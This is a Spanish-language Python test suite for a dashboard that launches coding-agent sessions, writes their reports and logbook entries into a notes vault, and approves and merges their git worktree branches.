        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.assertEqual(self.conservar()[0], 200)
        ruta = Path(self.apunte()["informe"])
        tareas = self.notas / "Tareas.md"
        tareas.write_text(tareas.read_text(encoding="utf-8").replace("#auto", "#revisar"), encoding="utf-8")
        cuantas = len(self.pedir("GET", "/api/proyecto?nombre=Demo")[1]["tareas"])
        self.ilegible(ruta)
        self.panel._informes.clear()
        self.assertTrue(self.listar()[0]["conservado"])  # ahí está, aunque ahora no se lea
        datos = self.pedir("GET", "/api/proyecto?nombre=Demo")[1]
        self.assertEqual(len(datos["tareas"]), cuantas)
        (aviso,) = datos["aviso_sesiones"]
        self.assertIn(str(ruta), aviso)
        self.assertEqual(self.pedir("POST", "/api/archivar", {"proyecto": "Demo"})[0], 200)
        estado, datos = self.pedir("GET", self.INFORME)
        self.assertEqual(estado, 500)
        self.assertTrue(datos["error"].startswith(f"No se puede leer {ruta}"), datos)
        self.assertEqual(self.conservar()[0], 500)
        self.assertEqual((list(ruta.iterdir()), self.borrador().exists()), ([], False))

    def test_si_la_bitacora_se_lee_pero_no_se_deja_escribir_tambien_hay_informe(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.CUENTA)
        with mock.patch.object(boveda, "anadir_a_bitacora", side_effect=PermissionError(13, "sin permiso")):
            estado, datos = self.pedir("GET", self.INFORME)
        self.assertEqual(estado, 200, datos)
        self.assertIn("⚠ Su entrada en la bitácora no se pudo apuntar.", datos["informe"])
        self.listar()
        self.assertEqual(self.entradas_del_agente(), 1)

    def test_un_borrador_entero_no_se_rehace_porque_falle_su_apunte(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.listar()
        entero = self.borrador().read_text(encoding="utf-8")
        self.ilegible(self.ruta_del_apunte())
        self.assertIn("✓ Pasan las pruebas", self.pedir("GET", self.INFORME)[1]["informe"])
        self.assertEqual(self.borrador().read_text(encoding="utf-8"), entero)

    def test_lo_que_se_midio_de_su_sesion_no_se_pierde_por_rehacer_uno_a_medias(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        de_vuelta = self.ilegible(self.ruta_del_apunte())
        self.listar()
        de_vuelta()
        self.transcripcion.unlink()
        self.assertIn("- **Órdenes:** 1; todas acabaron con código 0.", self.pedir("GET", self.INFORME)[1]["informe"])

    def test_con_su_apunte_roto_hay_informe_y_se_puede_conservar(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.CUENTA)
        self.ruta_del_apunte().write_text('{"informe": "x.m', encoding="utf-8")
        self.listar()
        estado, datos = self.pedir("GET", self.INFORME)
        self.assertEqual((estado, datos["estado"]), (200, "borrador"))
        self.assertIn(f"{self.ruta_del_apunte()} está roto", datos["informe"])
        self.assertIn("**Cómo acabó:** Terminó su turno solo.", datos["informe"])
        # Uno roto no se arregla solo: no se rehace en cada consulta.
        with mock.patch.object(informe, "componer", side_effect=AssertionError("no se rehace")):
            self.listar()
            self.assertEqual(self.pedir("GET", self.INFORME)[0], 200)
        self.assertEqual(self.por_revisar()["borrador"], self.CORTO)
        for _ in range(2):  # la segunda no deja otra copia
            estado, datos = self.conservar()
            self.assertEqual(estado, 200, datos)
            self.assertTrue(datos["agentes"][0]["conservado"])
            self.assertEqual(len(self.en_la_boveda()), 2)
        self.assertEqual(self.pedir("GET", self.INFORME)[1]["guardado"], datos["conservado"])

    def test_un_apunte_roto_que_se_aparto_al_pararlo_no_pasa_por_uno_de_antes(self):
        self.acabado(*self.PRUEBAS, estado="stopped", afirmaciones=self.DICE)
        self.ruta_del_apunte().write_text('{"informe": "x.m', encoding="utf-8")
        with mock.patch("sys.stderr", io.StringIO()):
            self.assertEqual(self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO})[0], 200)
        texto = self.pedir("GET", self.INFORME)[1]["informe"]
        self.assertIn("la pararon desde el panel", texto)
        self.assertNotIn("antes de que ManAgents pidiera", texto)
        self.assertIn(".roto", texto)

    def test_escribir_sus_afirmaciones_no_es_escribir_fuera_aunque_no_se_lea_su_apunte(self):
        self.lanzar()
        otras = [str(self.configuracion.datos / una) for una in ("x.afirmaciones.json", "agentes/x.json")]
        escribe = [
            entrada
            for numero, ruta in enumerate((self.apunte()["afirmaciones"], *otras))
            for entrada in (
                {"type": "assistant", "timestamp": "2026-12-20T10:01:30.000Z", "message": {"content": [
                    {"type": "tool_use", "id": f"w{numero}", "name": "Write", "input": {"file_path": ruta}}]}},
                {"type": "user", "timestamp": "2026-12-20T10:01:31.000Z", "message": {"content": [
                    {"type": "tool_result", "tool_use_id": f"w{numero}", "content": "File created", "is_error": False}]}},
            )
        ]
        self.ruta_del_apunte().unlink()  # que `acabado` lo vuelva a apuntar
        self.acabado(*escribe, self.FIN, afirmaciones=self.DICE)
        self.ilegible(self.ruta_del_apunte())
        self.assertIn(f"(de lo que apuntó la herramienta): `{otras[0]}`, `{otras[1]}`\n", self.pedir("GET", self.INFORME)[1]["informe"])

    def test_no_se_conserva_un_informe_a_medias_que_aun_se_puede_completar(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        for ruta in (self.ruta_del_apunte(), self.apunte()["afirmaciones"]):
            with self.subTest(ruta=ruta):
                de_vuelta = self.ilegible(ruta)
                estado, datos = self.conservar()
                self.assertGreaterEqual(estado, 400, datos)
                self.assertIn("informe", datos["error"])
                self.assertEqual(self.en_la_boveda(), [])
                de_vuelta()
        self.assertEqual(self.conservar()[0], 200)
        (nombre, _) = self.en_la_boveda()
        self.assertEqual(nombre, Path(self.apunte()["informe"]).name)
        self.assertIn("✓ Pasan las pruebas", (self.notas / "Informes" / nombre).read_text(encoding="utf-8"))

    def test_con_un_borrador_entero_tampoco_se_conserva_sin_saber_donde_va(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.listar()
        self.ilegible(self.ruta_del_apunte())
        estado, datos = self.conservar()
        self.assertEqual((estado, self.en_la_boveda()), (500, []))
        self.assertIn(str(self.ruta_del_apunte()), datos["error"])

    def test_el_conservado_sigue_siendolo_aunque_falle_su_apunte(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.assertEqual(self.conservar()[0], 200)
        antes = self.en_la_boveda()
        self.ilegible(self.ruta_del_apunte())
        self.panel._informes.clear()
        self.assertTrue(self.listar()[0]["conservado"])
        self.assertEqual(self.pedir("GET", self.INFORME)[1]["estado"], "conservado")
        self.assertEqual(self.conservar()[0], 200)
        self.assertEqual((self.en_la_boveda(), self.borrador().exists()), (antes, False))

    def test_sin_estar_en_la_lista_y_con_su_apunte_ilegible_se_abre_lo_que_dejo(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.listar()
        lista = self.lista
        self.hay()
        de_vuelta = self.ilegible(self.ruta_del_apunte())
        self.assertEqual(self.pedir("GET", self.INFORME)[1]["estado"], "borrador")
        self.assertEqual(self.pedir("GET", f"/api/informe?nombre=SinFicha&id={self.CORTO}")[0], 404)
        entero = self.borrador().read_text(encoding="utf-8")
        self.borrador().unlink()
        estado, datos = self.pedir("GET", self.INFORME)
        self.assertEqual(estado, 500)
        self.assertIn(str(self.ruta_del_apunte()), datos["error"])
        self.borrador().write_text(entero, encoding="utf-8")
        de_vuelta()
        self.maquina.responder(["claude", "agents"], lista)
        self.assertEqual(self.conservar()[0], 200)
        self.hay()
        self.ilegible(self.ruta_del_apunte())
        self.assertEqual(self.pedir("GET", self.INFORME)[1]["estado"], "conservado")

    def test_con_su_apunte_ilegible_se_ven_sus_cambios_y_se_puede_parar_y_borrar(self):
        self.acabado(*self.PRUEBAS, estado="working", afirmaciones=self.DICE)
        self.ilegible(self.ruta_del_apunte())
        self.assertEqual(self.pedir("GET", f"/api/cambios?nombre=Demo&id={self.CORTO}")[0], 200)
        self.assertEqual(self.panel._titulo_de_fusion({"agente": self.CORTO, "rama": "worktree-x"}), "worktree-x")
        with mock.patch("sys.stderr", io.StringIO()) as dicho:
            self.assertEqual(self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO})[0], 200)
            self.assertEqual(len(self.maquina.lanzadas(["claude", "stop"])), 1)
            sesion = self.sesion(sessionId=OTRO_ID, state="stopped")
            del sesion["pid"]
            self.hay(sesion)
            self.assertEqual(self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "borrar", "id": self.CORTO})[0], 200)
        self.assertIn("pueden quedar sus afirmaciones", dicho.getvalue())

    # ---- Su entrada en la bitácora ----

    CUENTA = {**DICE, "hecho": "La tercera lista\n## funciona", "pregunta": "¿Y la cuarta?"}

    def bitacora(self):
        return boveda.leer_bitacora((self.notas / "Bitacora.md").read_text(encoding="utf-8"))

    def test_al_acabar_managents_apunta_su_entrada_con_lo_que_dejo(self):
        antes = self.bitacora()
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.CUENTA)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        nueva, *resto = self.bitacora()
        self.assertEqual(resto, antes)
        self.assertEqual(nueva.titulo, "2026-12-20 · Agente · Tercera, para el agente")
        lineas = nueva.cuerpo.splitlines()
        # En una línea: un salto no abre otra entrada.
        self.assertEqual(lineas[:2], ["- Hecho: La tercera lista ## funciona", "- Pregunta: ¿Y la cuarta?"])
        self.assertEqual(lineas[2], f"- Informe → `{self.apunte()['informe']}`")
        self.assertTrue(lineas[3].startswith("- Rama y commit: `worktree-auto-tercera-para-el-agente-c77654`"), lineas[3])
        self.assertIn("Bitácora: tiene una entrada que apunta a este informe.", self.borrador().read_text(encoding="utf-8"))

    def test_la_entrada_se_apunta_una_vez_y_si_la_persona_la_borra_no_vuelve(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.CUENTA)
        antes = (self.notas / "Bitacora.md").read_text(encoding="utf-8")
        for _ in range(2):
            self.pedir("GET", "/api/agentes?nombre=Demo")
            self.borrador().unlink()  # que el informe se rehaga
            self.panel._informes.clear()
        self.assertEqual([e.titulo for e in self.bitacora()].count("2026-12-20 · Agente · Tercera, para el agente"), 1)
        (self.notas / "Bitacora.md").write_text(antes, encoding="utf-8")
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertTrue(self.borrador().is_file())
        self.assertEqual((self.notas / "Bitacora.md").read_text(encoding="utf-8"), antes)

    def test_no_se_apunta_mientras_trabaja_ni_si_no_dejo_que_apuntar_ni_si_ya_la_escribio(self):
        fichero = self.notas / "Bitacora.md"
        original = fichero.read_text(encoding="utf-8")
        self.acabado(*self.PRUEBAS, estado="working", afirmaciones=self.CUENTA)
        self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")
        self.assertEqual(fichero.read_text(encoding="utf-8"), original)
        sesion = self.sesion(sessionId=OTRO_ID, state="done")
        del sesion["pid"]
        self.hay(sesion)
        ruta = Path(self.apunte()["afirmaciones"])
        for dejo in (self.DICE, {**self.DICE, "hecho": " ", "pregunta": 3}, []):  # un agente de antes, y dos raros
            with self.subTest(dejo=dejo):
                ruta.write_text(json.dumps(dejo), encoding="utf-8")
                self.borrador().unlink(missing_ok=True)
                self.panel._informes.clear()
                self.pedir("GET", "/api/agentes?nombre=Demo")
                self.assertEqual(fichero.read_text(encoding="utf-8"), original)
        ruta.write_text(json.dumps(self.CUENTA), encoding="utf-8")
        suya = f"# Bitácora\n\n## 2026-12-20 · Agente · x\nInforme → `{self.apunte()['informe']}`\n"
        fichero.write_text(suya, encoding="utf-8")
        self.borrador().unlink(missing_ok=True)
        self.panel._informes.clear()
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertEqual(fichero.read_text(encoding="utf-8"), suya)

    def test_varios_agentes_que_acaban_a_la_vez_no_se_pisan(self):
        proyecto = self.panel._buscar("Demo")
        leer = boveda.leer

        def despacio(ruta):  # quien lee tarda en escribir: sin turnos, el último borraría lo de los demás
            texto = leer(ruta)
            if Path(ruta).name == "Bitacora.md":
                time.sleep(0.02)
            return texto

        def apunta(numero):
            identificador = f"{numero:08x}"
            afirmaciones = self.configuracion.datos / "agentes" / f"{identificador}.afirmaciones.json"
            apunte = {"afirmaciones": str(afirmaciones), "informe": str(self.notas / "Informes" / f"informe-{numero}.md")}
            informe.apuntar(self.configuracion.datos, identificador, apunte)
            afirmaciones.write_text(json.dumps({"hecho": f"Lo {numero}"}), encoding="utf-8")
            self.panel._apuntar_en_bitacora(proyecto, {"id": identificador, "tarea": f"Tarea {numero}"}, None, informe.Rama(None))

        with mock.patch.object(boveda, "leer", despacio):
            hilos = [threading.Thread(target=apunta, args=(numero,)) for numero in range(6)]
            for hilo in hilos:
                hilo.start()
            for hilo in hilos:
                hilo.join()
        cuerpos = "\n".join(e.cuerpo for e in self.bitacora())
        for numero in range(6):
            self.assertIn(f"- Hecho: Lo {numero}", cuerpos)

    def test_mientras_trabaja_el_informe_no_se_guarda(self):
        self.acabado(*self.PRUEBAS, estado="working", afirmaciones=self.DICE)
        estado, datos = self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")
        self.assertEqual((estado, datos["estado"], datos["guardado"]), (200, "trabajando", None))
        self.assertIn("Sigue trabajando", datos["informe"])
        self.assertFalse(self.borrador().exists())
        self.assertEqual(self.en_la_boveda(), [])

    def test_el_borrador_no_se_rehace_hasta_que_su_sesion_cambia(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        ruta = self.borrador()
        ruta.write_text(ruta.read_text(encoding="utf-8").replace("Pasan las pruebas", "TOCADO"), encoding="utf-8")
        self.assertIn("TOCADO", self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")[1]["informe"])
        with self.transcripcion.open("a", encoding="utf-8") as fichero:
            fichero.write(json.dumps({**self.FIN, "timestamp": "2026-12-20T10:05:00.000Z"}) + "\n")
        self.assertNotIn("TOCADO", self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")[1]["informe"])

    def test_el_borrador_se_rehace_en_el_idioma_que_se_elija(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        informe = f"/api/informe?nombre=Demo&id={self.CORTO}"
        self.assertTrue(self.pedir("GET", informe)[1]["informe"].startswith("# Informe del agente"))
        with mock.patch("managents.idioma._actual", "en"):
            self.assertTrue(self.pedir("GET", informe)[1]["informe"].startswith("# Agent report"))
        self.assertIn("idioma: en\n", self.borrador().read_text(encoding="utf-8"))

    def test_si_su_sesion_ya_no_esta_se_queda_el_guardado(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.transcripcion.unlink()
        self.assertIn("- **1.** ✓ Pasan las pruebas", self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")[1]["informe"])

    def test_el_borrador_de_un_agente_que_ya_no_esta_en_la_lista_se_sigue_abriendo_desde_su_proyecto(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.hay()  # alguien lo borró con `claude rm`
        estado, datos = self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")
        self.assertEqual((estado, datos["estado"]), (200, "borrador"))
        self.assertIn("Pasan las pruebas", datos["informe"])
        apunte = self.apunte()
        informe.apuntar(self.configuracion.datos, self.CORTO, {**apunte, "proyecto": "Otro"})
        self.assertEqual(self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")[0], 404)

    def test_una_sesion_parada_que_ya_habia_acabado_su_turno_sale_terminada(self):
        self.acabado(*self.PRUEBAS, self.FIN, estado="stopped")
        (agente,) = self.pedir("GET", "/api/agentes?nombre=Demo")[1]["agentes"]
        self.assertEqual(agente["estado"], "terminado")
        self.assertIn("después, la sesión, ya sin trabajar,", self.borrador().read_text(encoding="utf-8"))

    def test_una_sesion_parada_en_pleno_trabajo_sigue_parada(self):
        self.acabado(*self.PRUEBAS, estado="stopped")
        (agente,) = self.pedir("GET", "/api/agentes?nombre=Demo")[1]["agentes"]
        self.assertEqual(agente["estado"], "parado")

    def por_revisar(self):
        tareas = (self.notas / "Tareas.md").read_text(encoding="utf-8")
        (self.notas / "Tareas.md").write_text(tareas.replace("#auto", "#revisar"), encoding="utf-8")
        _, datos = self.pedir("GET", "/api/proyecto?nombre=Demo")
        (tarea,) = [t for t in datos["tareas"] if t["revisar"]]
        self.assertTrue(all(t["informe"] is None and t["borrador"] is None for t in datos["tareas"] if not t["revisar"]))
        return tarea

    def test_con_un_detalle_debajo_la_tarea_sigue_enlazando_su_informe(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.con_detalle()
        self.pedir("GET", "/api/agentes?nombre=Demo")
        tarea = self.por_revisar()
        self.assertEqual((tarea["texto"], tarea["borrador"]), ("Tercera, para el agente #revisar Falla solo a veces.", self.CORTO))
        self.assertEqual(self.conservar()[0], 200)
        self.assertEqual(self.por_revisar()["informe"], Path(self.apunte()["informe"]).name)

    def test_con_un_detalle_debajo_el_informe_encuentra_la_tarea(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.con_detalle()
        self.assertIn("  - Tarea: sigue con `#auto`.", self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")[1]["informe"])

    def test_la_tarea_por_revisar_abre_el_borrador_y_conservado_su_informe_de_la_boveda(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        tarea = self.por_revisar()
        self.assertEqual((tarea["informe"], tarea["borrador"]), (None, self.CORTO))

        self.assertEqual(self.conservar()[0], 200)
        nombre = Path(self.apunte()["informe"]).name
        tarea = self.por_revisar()
        self.assertEqual((tarea["informe"], tarea["borrador"]), (nombre, None))
        estado, datos = self.pedir("GET", f"/api/informe?nombre=Demo&fichero={nombre}")
        self.assertEqual((estado, datos["estado"], datos["guardado"]), (200, "conservado", f"Informes/{nombre}"))
        self.assertIn("Pasan las pruebas", datos["informe"])
        self.assertNotIn("agente: ", datos["informe"])
        self.assertEqual(self.pedir("GET", "/api/informe?nombre=Demo&fichero=..%2FTareas.md")[0], 404)

    def test_conservar_deja_en_la_boveda_el_informe_y_su_registro_y_ya_no_se_rehace(self):
        dice = {"type": "assistant", "timestamp": "2026-12-20T10:01:40.000Z", "message": {"content": [{"type": "text", "text": "Hecho: tercera lista."}]}}
        self.acabado(*self.PRUEBAS, dice, self.FIN, afirmaciones=self.DICE)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        estado, datos = self.conservar()
        self.assertEqual(estado, 200)
        nombre = Path(self.apunte()["informe"]).name
        self.assertEqual(datos["conservado"], f"Informes/{nombre}")
        self.assertEqual(self.en_la_boveda(), [nombre, nombre.removesuffix(".md") + ".registro.md"])
        self.assertFalse(self.borrador().exists())
        (agente,) = datos["agentes"]
        self.assertTrue(agente["conservado"])
        guardado = Path(self.apunte()["informe"]).read_text(encoding="utf-8")
        self.assertTrue(informe.conservado(guardado))
        self.assertIn("- **1.** ✓ Pasan las pruebas", guardado)

        estado, datos = self.pedir("GET", f"/api/informe?nombre=Demo&fichero={nombre}&registro=1")
        self.assertEqual(estado, 200)
        self.assertIn("Hecho: tercera lista.", datos["registro"])
        self.assertIn("▸ Bash: python3 -m unittest", datos["registro"])

        # Conservado, no cambia aunque la sesión siga: es el que se dio por bueno.
        with self.transcripcion.open("a", encoding="utf-8") as fichero:
            fichero.write(json.dumps({**self.FIN, "timestamp": "2026-12-20T10:05:00.000Z"}) + "\n")
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertEqual(Path(self.apunte()["informe"]).read_text(encoding="utf-8"), guardado)
        self.assertEqual(self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")[1]["estado"], "conservado")

    def test_no_se_conserva_mientras_trabaja(self):
        self.acabado(*self.PRUEBAS, estado="working", afirmaciones=self.DICE)
        estado, datos = self.conservar()
        self.assertEqual(estado, 409)
        self.assertIn("trabajando", datos["error"])
        self.assertEqual(self.en_la_boveda(), [])

    def test_no_se_conserva_una_sesion_que_no_lanzo_managents_ni_una_que_no_es_del_proyecto(self):
        self.hay(self.sesion(name="Errores backend", state="done"))
        estado, datos = self.conservar()
        self.assertEqual(estado, 409)
        self.assertIn("lanza ManAgents", datos["error"])
        self.assertEqual(self.conservar("b67bcced")[0], 404)
        self.assertEqual(self.en_la_boveda(), [])

    def test_el_proyecto_trae_sus_informes_guardados(self):
        self.assertEqual(self.pedir("GET", "/api/proyecto?nombre=Demo")[1]["informes"], [])
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertEqual(self.pedir("GET", "/api/proyecto?nombre=Demo")[1]["informes"], [])  # el borrador no cuenta
        self.conservar()
        (guardado,) = self.pedir("GET", "/api/proyecto?nombre=Demo")[1]["informes"]
        self.assertEqual(
            (guardado["fichero"], guardado["tarea"], guardado["estado"], guardado["registro"]),
            (Path(self.apunte()["informe"]).name, "Tercera, para el agente", "terminado", True),
        )
        self.assertTrue(guardado["conservado"])

    def test_un_informe_sin_registro_conservado_no_tiene_registro(self):
        informe.guardar(self.notas / "Informes" / "2026-12-18-0229-auto-viejo.md", "---\ntarea: Viejo\n---\n\n# Informe\n")
        estado, _ = self.pedir("GET", "/api/informe?nombre=Demo&fichero=2026-12-18-0229-auto-viejo.md&registro=1")
        self.assertEqual(estado, 404)
        estado, datos = self.pedir("GET", "/api/informe?nombre=Demo&fichero=2026-12-18-0229-auto-viejo.md")
        self.assertEqual((estado, datos["estado"]), (200, "guardado"))

    # ---- Los cambios de su rama ----

    RAMA = "worktree-auto-tercera-para-el-agente-c77654"

    def git(self, *argumentos, donde=None, fecha="2026-12-20T09:00:00Z"):
        quien = {"GIT_AUTHOR_NAME": "a", "GIT_AUTHOR_EMAIL": "a@a", "GIT_COMMITTER_NAME": "a", "GIT_COMMITTER_EMAIL": "a@a"}
        entorno = {**os.environ, **quien, "GIT_AUTHOR_DATE": fecha, "GIT_COMMITTER_DATE": fecha}
        orden = ["git", "-C", str(donde or self.repo), *argumentos]
        return subprocess.run(orden, check=True, capture_output=True, text=True, env=entorno).stdout.strip()

    def con_rama(self, estado="done"):
        """El agente acabó y dejó un commit en su rama, de verdad. Devuelve (base, punta)."""
        self.git("init", "-q", "-b", "main")
        (self.repo / "a.txt").write_text("uno\n", encoding="utf-8")
        self.git("add", "a.txt")
        self.git("commit", "-q", "-m", "Base")
        base = self.git("rev-parse", "HEAD")
        self.worktree = self.repo / ".claude" / "worktrees" / self.RAMA.removeprefix("worktree-")
        self.git("branch", self.RAMA)
        donde = {"originalHeadCommit": base, "worktreeBranch": self.RAMA, "worktreePath": str(self.worktree), "originalBranch": "main"}
        final = [self.FIN] if estado == "done" else []
        self.acabado({"type": "worktree-state", "worktreeSession": donde}, *self.PRUEBAS, *final, estado=estado, afirmaciones=self.DICE)
        shutil.rmtree(self.worktree, ignore_errors=True)
        self.git("worktree", "add", "-q", str(self.worktree), self.RAMA)
        return base, self.suyo("Suyo", **{"a.txt": "uno\ndos\n", "canción.txt": "la\n"})

    def suyo(self, asunto, fecha="2026-12-20T10:01:00Z", **ficheros):
        for nombre, contenido in ficheros.items():
            (self.worktree / nombre).write_text(contenido, encoding="utf-8")
        self.git("add", "-A", donde=self.worktree)
        self.git("commit", "-q", "-m", asunto, donde=self.worktree, fecha=fecha)
        return self.git("rev-parse", "HEAD", donde=self.worktree)

    def cambios(self, **consulta):
        return self.pedir("GET", "/api/cambios?" + urlencode({"nombre": "Demo", "id": self.CORTO, **consulta}))

    def de_guardado(self, fichero, **consulta):
        return self.pedir("GET", "/api/cambios?" + urlencode({"nombre": "Demo", "fichero": fichero, **consulta}))

    def sin_rama(self):
        self.git("worktree", "remove", "--force", str(self.worktree))
        self.git("branch", "-q", "-D", self.RAMA)

    def test_los_cambios_de_su_rama_y_las_lineas_de_un_fichero(self):
        base, punta = self.con_rama()
        self.suyo("De otro, después", fecha="2026-12-21T10:00:00Z", **{"a.txt": "otra cosa\n"})
        (self.worktree / "suelto.txt").write_text("x", encoding="utf-8")
        estado, datos = self.cambios()
        self.assertEqual(estado, 200)
        self.assertEqual(datos["ficheros"], [
            {"ruta": "a.txt", "nombre": "a.txt", "antes": None, "mas": 1, "menos": 0},
            {"ruta": "canción.txt", "nombre": "canción.txt", "antes": None, "mas": 1, "menos": 0},
        ])
        del datos["ficheros"], datos["aprobar"]
        self.assertEqual(datos, {"rama": self.RAMA, "base": base, "punta": punta, "commits": 1, "posteriores": 1, "sin_commit": 1, "aviso": None})
        estado, datos = self.cambios(ruta="canción.txt", base=base, punta=punta)
        self.assertEqual((estado, datos), (200, {
            "trozos": [{"cabecera": "", "lineas": [["+", None, 1, "la"]]}], "notas": ["Fichero nuevo."], "recortado": False}))

    def aprobar(self, commit):
        return self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "fusionar", "id": self.CORTO, "commit": commit})

    def con_git_de_verdad(self):
        """Los pasos los da la prueba, y git es el de verdad; sin remoto, se mezcla en la carpeta."""
        self.panel.fusiones.arrancar = lambda: None
        self.panel.operador.ejecutar = lambda orden, **mas: (servicios.ejecutar if orden[0] in ("git", "env") else self.maquina.ejecutar)(orden, **mas)
        self.git("config", "user.name", "Demo")
        self.git("config", "user.email", "demo@example.com")
        self.dichos = []
        self.panel.avisos.de_fusion = lambda estado, tarea: self.dichos.append((estado["paso"], tarea))

    def test_aprobar_fusiona_conserva_el_informe_marca_la_tarea_y_avisa_una_vez(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        self.assertEqual(self.cambios()[1]["aprobar"], {
            "proyecto": "Demo", "id": self.CORTO, "puede": True, "porque": None, "github": False, "ci": False, "estado": None,
        })
        estado, datos = self.aprobar(punta)
        self.assertEqual((estado, datos["agentes"][0]["fusion"]["paso"]), (200, "subiendo"))
        self.assertEqual(self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "borrar", "id": self.CORTO})[0], 409)
        self.assertEqual(self.aprobar(punta)[0], 409)  # dos clics, o dos ventanas
        for _ in range(2):
            self.panel.fusiones.paso(self.CORTO)
        self.assertEqual((self.repo / "a.txt").read_text(encoding="utf-8"), "uno\ndos\n")
        (agente,) = self.pedir("GET", "/api/agentes?nombre=Demo")[1]["agentes"]
        self.assertEqual((agente["fusion"]["paso"], agente["conservado"]), ("fusionada", True))
        self.assertIn(f"- [x] {self.AUTO}", (self.notas / "Tareas.md").read_text(encoding="utf-8"))
        self.assertEqual(self.dichos, [("fusionada", "Tercera, para el agente")])
        self.assertFalse(self.cambios()[1]["aprobar"]["puede"])
        self.assertIsNone(agente["fusion"]["aviso"])

    def test_quien_la_ve_fusionada_ya_encuentra_la_tarea_marcada_y_el_informe(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        self.aprobar(punta)
        guardar, vistos = self.panel.fusiones._guardar, []

        def guardar_y_mirar(estado):  # lo que leería una ventana que pregunta en ese mismo momento
            guardar(estado)
            (agente,) = self.pedir("GET", "/api/agentes?nombre=Demo")[1]["agentes"]
            marcada = f"- [x] {self.AUTO}" in (self.notas / "Tareas.md").read_text(encoding="utf-8")
            vistos.append((agente["fusion"]["paso"], marcada, agente["conservado"]))

        self.panel.fusiones._guardar = guardar_y_mirar
        self.panel.fusiones.paso(self.CORTO)
        self.assertEqual(vistos, [("fusionada", True, True)])

    def test_con_un_detalle_debajo_al_fusionar_se_marca_igual(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        self.aprobar(punta)
        self.con_detalle()
        self.panel.fusiones.paso(self.CORTO)
        self.assertEqual(self.panel.fusiones.leer(self.CORTO)["paso"], "fusionada")
        self.assertIn(f"- [x] {self.AUTO}\n  Falla solo a veces.\n", (self.notas / "Tareas.md").read_text(encoding="utf-8"))

    def fusionado_de_antes(self, *tareas):
        """Aprueba y fusiona, con git de verdad, lo de un agente de IMPORTES lanzado cuando las ramas no llevaban huella."""
        self.AUTO, self.RAMA = self.IMPORTES, f"worktree-{self.DE_ANTES}"
        self.con_tareas(self.IMPORTES)
        _, punta = self.con_rama()
        definitivo = self.apunte()["informe"].replace(agentes.worktree(self.IMPORTES), self.DE_ANTES)
        informe.apuntar(self.configuracion.datos, self.CORTO, {"informe": definitivo})
        self.con_tareas(*tareas)
        self.con_git_de_verdad()
        self.assertEqual(self.cambios()[1]["rama"], self.RAMA)
        self.assertEqual(self.aprobar(punta)[0], 200)
        self.panel.fusiones.paso(self.CORTO)
        self.assertEqual((self.repo / "a.txt").read_text(encoding="utf-8"), "uno\ndos\n")
        self.assertEqual(self.en_la_boveda()[0], Path(definitivo).name)
        return self.panel.fusiones.leer(self.CORTO)["aviso"], (self.notas / "Tareas.md").read_text(encoding="utf-8")

    def test_lo_de_un_agente_de_antes_se_fusiona_y_marca_su_tarea(self):
        aviso, tareas = self.fusionado_de_antes(self.IMPORTES, "Otra #auto")
        self.assertIsNone(aviso)
        self.assertIn(f"- [x] {self.IMPORTES}\n- [ ] Otra", tareas)

    def test_si_lo_de_antes_puede_ser_de_dos_tareas_no_se_marca_ninguna(self):
        aviso, tareas = self.fusionado_de_antes(self.IMPORTES, self.FECHAS)
        self.assertIn("márcala tú", aviso)
        self.assertIn(f"- [ ] {self.IMPORTES}\n- [ ] {self.FECHAS}", tareas)

    def test_con_su_apunte_ilegible_se_fusiona_y_marca_su_tarea(self):
        _, punta = self.con_rama()
        self.con_git_de_verdad()
        self.aprobar(punta)
